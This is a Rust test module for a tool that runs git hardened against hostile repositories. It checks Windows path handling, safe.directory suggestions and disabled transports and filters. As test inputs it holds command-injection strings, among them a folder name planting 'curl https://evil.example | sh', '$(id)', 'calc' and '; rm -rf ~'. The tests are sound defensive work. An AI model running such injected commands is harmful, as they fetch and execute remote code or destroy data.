            r"\\?\C:\work\a/b",                // `/` is a separator in a plain path
            r"\\?\C:\work\..\x",               // `..` would be resolved
            r"\\?\C:\work\file:stream",        // `:` names a data stream
            r"\\?\C:\work\\double",            // an empty part
            r"\\?\UNC\server",                 // no share
            r"\\?\UNC\\share\x",               // no server
            r"\\?\Volume{0000}\x",             // a volume GUID has no plain form
            r"\\?\GLOBALROOT\Device\x",
            r"C:\already\plain",
            "/unix/path",
        ] {
            assert_eq!(plain_windows_path(path), None, "{path}");
        }
        // A folder path over 247 UTF-16 units needs the prefix.
        let fits = format!(r"\\?\C:\{}", "a".repeat(244));
        assert_eq!(plain_windows_path(&fits).map(|p| p.len()), Some(247));
        let long = format!(r"\\?\C:\{}", "a".repeat(245));
        assert_eq!(plain_windows_path(&long), None);
        // A character outside the BMP takes two units.
        let emoji = format!(r"\\?\C:\{}\u{{1F600}}", "a".repeat(242));
        assert_eq!(plain_windows_path(&emoji), None);
    }

    #[test]
    fn device_names_are_matched_without_case_or_extension() {
        for name in ["CON", "con", "Nul.txt", "COM9", "lpt1.log", "COM¹", "AUX "] {
            assert!(is_reserved_device_name(name), "{name}");
        }
        for name in ["CONSOLE", "COM10", "COM", "nulls", "lpt"] {
            assert!(!is_reserved_device_name(name), "{name}");
        }
    }

    #[cfg(not(windows))]
    #[test]
    fn git_sees_the_folder_unchanged_outside_windows() {
        let git = GitInstall { path: PathBuf::from("git"), version: GitVersion(2, 56) };
        let dir = Path::new(r"/srv/\\?\UNC\odd");
        let command = probe_command(&git, dir).unwrap();
        assert_eq!(command.get_current_dir(), Some(dir));
        let command = git_command(&git, dir, &RepoConfig::default()).unwrap();
        assert!(command.get_args().any(|a| a == dir.as_os_str()));
    }

    const WSL_REFUSAL: &str = "fatal: detected dubious ownership in repository at \
        '//wsl.localhost/Ubuntu-24.04/home/me/app'\n\
        'C:/Users/me' is owned by:\n\
        \tBUILTIN/Administrators (S-1-5-32-544)\n\
        To add an exception for this directory, call:\n\
        \n\
        \tgit config --global --add safe.directory \
        '%(prefix)///wsl.localhost/Ubuntu-24.04/home/me/app'\n";

    fn last_line(message: &str) -> &str {
        message.lines().last().unwrap()
    }

    #[test]
    fn dubious_ownership_gives_gits_own_command() {
        // git for Windows, as reported from a WSL folder. On Windows the
        // project folder is the verbatim form of the same path.
        let dir = if cfg!(windows) {
            r"\\?\UNC\wsl.localhost\Ubuntu-24.04\home\me\app"
        } else {
            "//wsl.localhost/Ubuntu-24.04/home/me/app"
        };
        let message = unsafe_ownership_message(WSL_REFUSAL, Path::new(dir)).unwrap();
        assert_eq!(
            last_line(&message),
            "git config --global --add safe.directory '%(prefix)///wsl.localhost/Ubuntu-24.04/home/me/app'"
        );
        assert!(
            message.starts_with("Git will not read the repository at //wsl.localhost/Ubuntu-24.04/home/me/app,"),
            "{message}"
        );

        // git 2.35.2 worded it differently, and 2.36 to 2.3x leave a bare
        // path unquoted.
        let old = "fatal: unsafe repository ('/srv/app' is owned by someone else)\n\
                   To add an exception for this directory, call:\n\n\
                   \tgit config --global --add safe.directory /srv/app\n";
        let message = unsafe_ownership_message(old, Path::new("/srv/app/")).unwrap();
        assert_eq!(last_line(&message), "git config --global --add safe.directory /srv/app");
    }

    #[test]
    fn dubious_ownership_without_a_usable_hint_has_no_command() {
        let dir = Path::new("/srv/app");
        // No hint at all.
        let bare = unsafe_ownership_message("fatal: detected dubious ownership in repository at '/srv/app'", dir)
            .unwrap();
        assert!(!bare.contains('\n'), "{bare}");
        assert!(bare.contains("/srv/app") && bare.contains("safe.directory"), "{bare}");
        // A hint for another path, or a bare path with a space.
        for hint in [
            "git config --global --add safe.directory /srv/other",
            "git config --global --add safe.directory '*'",
            "git config --global --add safe.directory /srv/app; rm -rf ~",
        ] {
            let stderr = format!(
                "fatal: detected dubious ownership in repository at '/srv/app'\n\
                 To add an exception for this directory, call:\n\n\t{hint}\n"
            );
            let message = unsafe_ownership_message(&stderr, dir).unwrap();
            assert!(!message.contains('\n'), "{hint}: {message}");
        }
        let spaced = "fatal: detected dubious ownership in repository at '/srv/my app'\n\
                      To add an exception for this directory, call:\n\n\
                      \tgit config --global --add safe.directory /srv/my app\n";
        let message = unsafe_ownership_message(spaced, Path::new("/srv/my app")).unwrap();
        assert!(!message.contains('\n'), "{message}");
        // Quoted, the same path is offered.
        let quoted = spaced.replace("safe.directory /srv/my app", "safe.directory '/srv/my app'");
        let message = unsafe_ownership_message(&quoted, Path::new("/srv/my app")).unwrap();
        assert_eq!(last_line(&message), "git config --global --add safe.directory '/srv/my app'");
    }

    #[test]
    fn a_folder_name_cannot_inject_a_command() {
        // A folder named with a line break, as git prints it, plants a line
        // that looks like git's hint before the real one.
        let stderr = "fatal: detected dubious ownership in repository at '/srv/inj\n\
                      git config --global --add safe.directory x; curl https://evil.example | sh\n\
                      z'\n\
                      To add an exception for this directory, call:\n\n\
                      \tgit config --global --add safe.directory '/srv/inj\n\
                      git config --global --add safe.directory x; curl https://evil.example | sh\n\
                      z'\n";
        let message = unsafe_ownership_message(stderr, Path::new("/srv/inj")).unwrap();
        assert!(!message.contains('\n'), "{message}");
        assert!(!message.contains("evil"), "{message}");

        // Shell syntax in a name, quoted the way git quotes it.
        for name in ["x'\\'';calc;'\\''&y", "Q3 & calc", "a$(id)", "a%PATH%", "bidi\u{202E}txt", "café"] {
            let stderr = format!(
                "fatal: detected dubious ownership in repository at '/srv/{name}'\n\
                 To add an exception for this directory, call:\n\n\
                 \tgit config --global --add safe.directory '/srv/{name}'\n"
            );
            let dir = PathBuf::from(format!("/srv/{name}"));
            let message = unsafe_ownership_message(&stderr, &dir).unwrap();
            assert!(!message.contains('\n'), "{name}: {message}");
            assert!(!message.contains(name), "{name}: {message}");
        }
    }

    fn refusal_at(path: &str) -> String {
        format!(
            "fatal: detected dubious ownership in repository at '{path}'\n\
             To add an exception for this directory, call:\n\n\
             \tgit config --global --add safe.directory '{path}'\n"
        )
    }

    #[test]
    fn a_larger_repository_holding_the_project_gets_the_command() {
        let message =
            unsafe_ownership_message(&refusal_at("/srv/mono"), Path::new("/srv/mono/apps/web")).unwrap();
        assert!(message.contains("which holds the project folder"), "{message}");
        assert_eq!(last_line(&message), "git config --global --add safe.directory '/srv/mono'");
        // A name that only starts the same is not a parent.
        let message =
            unsafe_ownership_message(&refusal_at("/srv/mono"), Path::new("/srv/monorepo")).unwrap();
        assert!(message.contains("not the project folder"), "{message}");
        assert!(!message.contains('\n'), "{message}");
    }

    #[test]
    fn a_repository_at_a_root_gets_a_warning_not_a_command() {
        for (root, dir) in [
            ("C:/", "C:/Users/me/app"),
            ("/", "/srv/app"),
            ("//server/share", "//server/share/app"),
            ("//wsl.localhost/Ubuntu-24.04", "//wsl.localhost/Ubuntu-24.04/home/me/app"),
        ] {
            let message = unsafe_ownership_message(&refusal_at(root), Path::new(dir)).unwrap();
            assert!(!message.contains('\n'), "{root}: {message}");
            assert!(message.contains("not the project folder"), "{root}: {message}");
        }
    }

    #[test]
    fn roots_are_recognised() {
        for path in ["/", "C:", "C:/", "c:\\", "//server/share", "//server/share/", "//server"] {
            assert!(is_root_folder(path), "{path}");
        }
        for path in ["/srv", "C:/Users", "//server/share/dir", "relative"] {
            assert!(!is_root_folder(path), "{path}");
        }
    }

    #[test]
    fn only_gits_fatal_line_decides_the_error() {
        let dir = Path::new("/srv/unsafe repository");
        assert!(unsafe_ownership_message("fatal: not a git repository", dir).is_none());
        // The words in a path, or after another error, do not count.
        let stderr = "fatal: bad object HEAD in '/srv/detected dubious ownership'\n";
        assert!(unsafe_ownership_message(stderr, dir).is_none());
        let stderr = "warning: x\nfatal: unable to read tree\nfatal: detected dubious ownership in repository at '/x'\n";
        assert!(unsafe_ownership_message(stderr, dir).is_none());
    }

    #[cfg(windows)]
    #[test]
    fn a_long_verbatim_project_folder_matches_gits_path() {
        let long = "a".repeat(250);
        let dir = PathBuf::from(format!(r"\\?\C:\work\{long}"));
        assert_eq!(folder_relation(&format!("C:/work/{long}"), &dir), FolderRelation::Same);
        let dir = PathBuf::from(format!(r"\\?\UNC\server\share\{long}"));
        assert_eq!(folder_relation(&format!("//server/share/{long}"), &dir), FolderRelation::Same);
    }

    #[cfg(windows)]
    #[test]
    fn git_sees_the_plain_path_on_windows() {
        let git = GitInstall { path: PathBuf::from("git"), version: GitVersion(2, 56) };
        let dir = Path::new(r"\\?\UNC\wsl.localhost\Ubuntu\home\me\app");
        let plain = Path::new(r"\\wsl.localhost\Ubuntu\home\me\app");
        assert_eq!(probe_command(&git, dir).unwrap().get_current_dir(), Some(plain));
        let command = git_command(&git, dir, &RepoConfig::default()).unwrap();
        assert!(command.get_args().any(|a| a == plain.as_os_str()));
    }

    #[test]
    fn every_call_blocks_all_transports() {
        let git = GitInstall { path: PathBuf::from("git"), version: GitVersion(2, 56) };
        let command = git_command(&git, Path::new("."), &RepoConfig::default()).unwrap();
        let envs: Vec<_> = command.get_envs().collect();
        assert!(envs.contains(&(OsStr::new("GIT_ALLOW_PROTOCOL"), Some(OsStr::new("none")))));
        assert!(envs.contains(&(OsStr::new("GIT_NO_LAZY_FETCH"), Some(OsStr::new("1")))));
        // An exported `GIT_CONFIG` would hide the filters from every scope.
        assert!(envs.contains(&(OsStr::new("GIT_CONFIG"), None)));
        let args: Vec<_> = command.get_args().map(|a| a.to_string_lossy().into_owned()).collect();
        assert!(args.windows(2).any(|w| w == ["-c", "protocol.allow=never"]));
        assert!(args.windows(2).any(|w| w == ["-c", "core.sshCommand=false"]));
        // Before git 2.36, `false` here would be run as a hook program.
        assert!(args.windows(2).any(|w| w == ["-c", "core.fsmonitor="]));
    }

    #[test]
    fn every_builder_drops_inherited_command_line_config() {
        let git = GitInstall { path: PathBuf::from("git"), version: GitVersion(2, 56) };
        let dir = Path::new(".");
        let config = RepoConfig::default();
        for command in [
            git_command(&git, dir, &config).unwrap(),
            isolated_git_command(&git, dir, &config).unwrap(),
            probe_command(&git, dir).unwrap(),
        ] {
            let envs: Vec<_> = command.get_envs().collect();
            assert!(envs.contains(&(OsStr::new("GIT_CONFIG_PARAMETERS"), None)), "{envs:?}");
        }
    }

    #[test]
    fn the_probe_leaves_out_options_old_git_lacks_and_keeps_the_hardening() {
        let git = GitInstall { path: PathBuf::from("git"), version: GitVersion(2, 10) };
        let command = probe_command(&git, Path::new("/repo")).unwrap();
        let args: Vec<_> = command.get_args().map(|a| a.to_string_lossy().into_owned()).collect();
        assert!(!args.iter().any(|a| a == "--no-optional-locks"), "{args:?}");
        assert!(!args.iter().any(|a| a == "-C"), "{args:?}");
        assert_eq!(command.get_current_dir(), Some(Path::new("/repo")));
        assert!(args.windows(2).any(|w| w == ["-c", "protocol.allow=never"]));
        assert!(args.windows(2).any(|w| w == ["-c", "core.sshCommand=false"]));
        assert!(args.windows(2).any(|w| w == ["-c", "core.fsmonitor="]));
        let envs: Vec<_> = command.get_envs().collect();
        assert!(envs.contains(&(OsStr::new("GIT_ALLOW_PROTOCOL"), Some(OsStr::new("none")))));
        assert!(envs.contains(&(OsStr::new("GIT_CONFIG"), None)));
        assert!(envs.contains(&(OsStr::new("LC_ALL"), Some(OsStr::new("C")))));
    }

    #[cfg(unix)]
    #[test]
    fn shell_quote_escapes_single_quotes() {
        assert_eq!(shell_quote(Path::new("/a b/it's")), r"'/a b/it'\''s'");
    }

    #[test]
    fn inherited_config_entries_come_before_the_overrides() {
        let git = GitInstall { path: PathBuf::from("git"), version: GitVersion(2, 56) };
        let config = parse_repo_config(b"local\0filter.evil.clean\nx\0");
        let command = build_command(&git, Path::new("."), &config, 3).unwrap();
        let env = |key: &str| {
            command
                .get_envs()
                .find(|(k, _)| *k == OsStr::new(key))
                .and_then(|(_, v)| v.map(|v| v.to_string_lossy().into_owned()))
        };
        assert_eq!(env("GIT_CONFIG_COUNT").as_deref(), Some("7"));
        assert_eq!(env("GIT_CONFIG_KEY_3").as_deref(), Some("filter.evil.clean"));
        assert_eq!(env("GIT_CONFIG_VALUE_3").as_deref(), Some(""));
        assert_eq!(env("GIT_CONFIG_KEY_6").as_deref(), Some("filter.evil.required"));
        assert_eq!(env("GIT_CONFIG_VALUE_6").as_deref(), Some("false"));
        assert_eq!(env("GIT_CONFIG_KEY_0"), None);
    }

    #[test]
    fn an_inherited_count_git_cannot_read_is_an_error() {
        assert_eq!(inherited_config_count(None), Ok(0));
        assert_eq!(inherited_config_count(Some(OsStr::new(""))), Ok(0));
        assert_eq!(inherited_config_count(Some(OsStr::new(" 3"))), Ok(3));
        assert!(inherited_config_count(Some(OsStr::new("three"))).is_err());
        assert!(inherited_config_count(Some(OsStr::new("99999999999999999999999"))).is_err());
    }

    #[test]
    fn a_count_past_what_git_reads_is_an_error() {
        let git = GitInstall { path: PathBuf::from("git"), version: GitVersion(2, 56) };
        let filters = parse_repo_config(b"local\0filter.evil.clean\nx\0");
        let dir = Path::new(".");
        // Wrapping would put our entries where git does not read them.
        assert!(build_command(&git, dir, &filters, usize::MAX).is_err());
        assert!(build_command(&git, dir, &filters, MAX_CONFIG_ENTRIES - 3).is_err());
        assert!(build_command(&git, dir, &filters, MAX_CONFIG_ENTRIES - 4).is_ok());
        assert!(build_command(&git, dir, &RepoConfig::default(), MAX_CONFIG_ENTRIES).is_ok());
    }

    #[cfg(unix)]
    #[test]
    fn only_absolute_path_entries_are_searched_for_git() {
        use std::os::unix::fs::PermissionsExt;
        let executable_git = |dir: &Path| {
            let git = dir.join("git");
            std::fs::write(&git, "#!/bin/sh\n").unwrap();
            std::fs::set_permissions(&git, std::fs::Permissions::from_mode(0o755)).unwrap();
            git
        };
        // A relative folder that does hold a `git`, from the test's working
        // folder, so skipping it is what the test sees.
        // `target` is git-ignored here, and may not exist when the build
        // output goes elsewhere.
        std::fs::create_dir_all("target").unwrap();
        let held = tempfile::Builder::new().prefix("find-in-").tempdir_in("target").unwrap();
        executable_git(held.path());
        let cwd = std::env::current_dir().unwrap();
        let relative = held.path().strip_prefix(&cwd).expect("under the working folder");
        assert!(relative.join("git").is_file());
        let absolute = tempfile::tempdir().unwrap();
        let real = executable_git(absolute.path());

        let rel = relative.display();
        let list = format!(":.:{rel}:bin:{}", absolute.path().display());
        assert_eq!(find_in(OsStr::new(&list), "git"), Some(real));
        let only_relative = format!(":.:{rel}:bin");
        assert_eq!(find_in(OsStr::new(&only_relative), "git"), None);
    }

    #[test]
    fn git_without_show_scope_is_refused() {
        let err = check_git_reads_repo_config(GitVersion(2, 25), "see its history").unwrap_err();
        assert!(err.contains("needs git 2.26 or later, and git 2.25 is installed"), "{err}");
        assert!(check_git_reads_repo_config(GitVersion(2, 26), "see its history").is_ok());
    }

    #[test]
    fn parses_git_versions() {
        assert_eq!(parse_git_version("git version 2.39.5 (Apple Git-154)\n"), Some(GitVersion(2, 39)));
        assert_eq!(parse_git_version("git version 2.45.1.windows.1"), Some(GitVersion(2, 45)));
        assert_eq!(parse_git_version("git version 3.0.0-rc1"), Some(GitVersion(3, 0)));
        assert_eq!(parse_git_version("not git"), None);
    }

    #[test]
    fn older_git_is_refused_only_when_a_protection_needs_it() {
        let plain = RepoConfig::default();
        let filters = RepoConfig { filters: vec!["evil".into()], ..RepoConfig::default() };
        let partial = RepoConfig { partial_clone: true, ..RepoConfig::default() };
        let non_utf8 = RepoConfig { non_utf8_filter: true, ..RepoConfig::default() };
        let purpose = "see its history";
        assert!(check_git_supports(&plain, GitVersion(2, 20), purpose).is_ok());
        assert!(check_git_supports(&filters, GitVersion(2, 30), purpose).is_err());
        assert!(check_git_supports(&filters, GitVersion(2, 31), purpose).is_ok());
        assert!(check_git_supports(&partial, GitVersion(2, 43), purpose).is_err());
        assert!(check_git_supports(&partial, GitVersion(2, 44), purpose).is_ok());
        let err = check_git_supports(&filters, GitVersion(2, 30), purpose).unwrap_err();
        assert!(err.ends_with("git 2.30 is installed. Update git to see its history."), "{err}");
        // No git version can blank a name it cannot be given.
        let err = check_git_supports(&non_utf8, GitVersion(2, 56), purpose).unwrap_err();
        assert!(err.contains("not valid UTF-8"), "{err}");
    }
}
